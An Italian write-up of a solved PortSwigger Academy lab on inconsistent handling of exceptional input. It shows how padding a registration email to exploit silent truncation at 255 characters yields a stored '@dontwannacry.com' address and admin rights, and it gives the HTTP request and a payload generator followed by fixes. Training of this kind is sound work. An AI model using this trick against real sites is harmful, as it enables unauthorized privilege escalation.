# Lab 06 — Gestione incoerente di input eccezionali

![Status](https://img.shields.io/badge/Status-Solved-2ea043?style=flat-square)
![Platform](https://img.shields.io/badge/Platform-PortSwigger%20Academy-ff6633?style=flat-square)
![Category](https://img.shields.io/badge/Category-Business%20Logic-0d9488?style=flat-square)
![Difficulty](https://img.shields.io/badge/Difficulty-Practitioner-d29922?style=flat-square)

**Italiano** · [English](../en/business-logic/06-inconsistent-handling-of-exceptional-input.md) · [Indice del modulo](README.md) · [Indice generale](../README.md) · [Cheatsheet](../cheatsheets/)

| Campo | Dettaglio |
| :--- | :--- |
| **Stato** | Completato |
| **Livello** | Practitioner |
| **Tempo effettivo** | — |
| **Note sessione** | Troncamento email a 255 char (238 + 17) — micro-indizio |
| **Strumento** | Burp Suite Community (Repeater, Email client) |
| **Classe** | Input Truncation / Logic Flaw (CWE-20, CWE-840) |

## 📌 Sintesi

La registrazione valida e consegna la mail sull'indirizzo completo,
ma il backend salva il campo email troncandolo silenziosamente a 255
caratteri. Con un prefisso da `255 - 17 = 238` caratteri seguito da
`@dontwannacry.com.<tuo-sottodominio>`, la conferma arriva sul proprio
server email mentre il valore salvato termina con `@dontwannacry.com`,
sbloccando i privilegi admin.

## 🔍 Meccanismo e Attacco

- **Osservazione:** inviando una email molto lunga prima della `@`, la
  risposta non va in errore ma nel profilo compare troncata a **255
  caratteri**.
- **Setup:** calcolata la lunghezza di `@dontwannacry.com` (17 char),
  costruito il prefisso da `238` char (`255 - 17`) e aggiunto il
  proprio sottodominio di posta per ricevere il link di conferma.

```http
POST /register HTTP/2
Host: <lab-id>.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=test&email=<238x 'a'>%40dontwannacry.com.<sottodominio>&password=test

# Generatore payload (da incollare in Repeater):
# python3 -c 'print("a"*238 + "@dontwannacry.com.<sottodominio>")'
# Risultato salvato (255 char): <238x 'a'>@dontwannacry.com
```

## 🔧 Prevenzione e Note VDP

- Non fidarsi dello status `200`/`302` della `POST`: ricontrollare
  sempre il valore **salvato** (`GET` profilo/API) e testare limiti
  di lunghezza (`> 100 / 255 / 320`) in Repeater.
- **Fix:** rifiutare input oltre la lunghezza massima invece di
  troncarli e gestire i permessi da ruoli server-side, mai dal
  suffisso email.
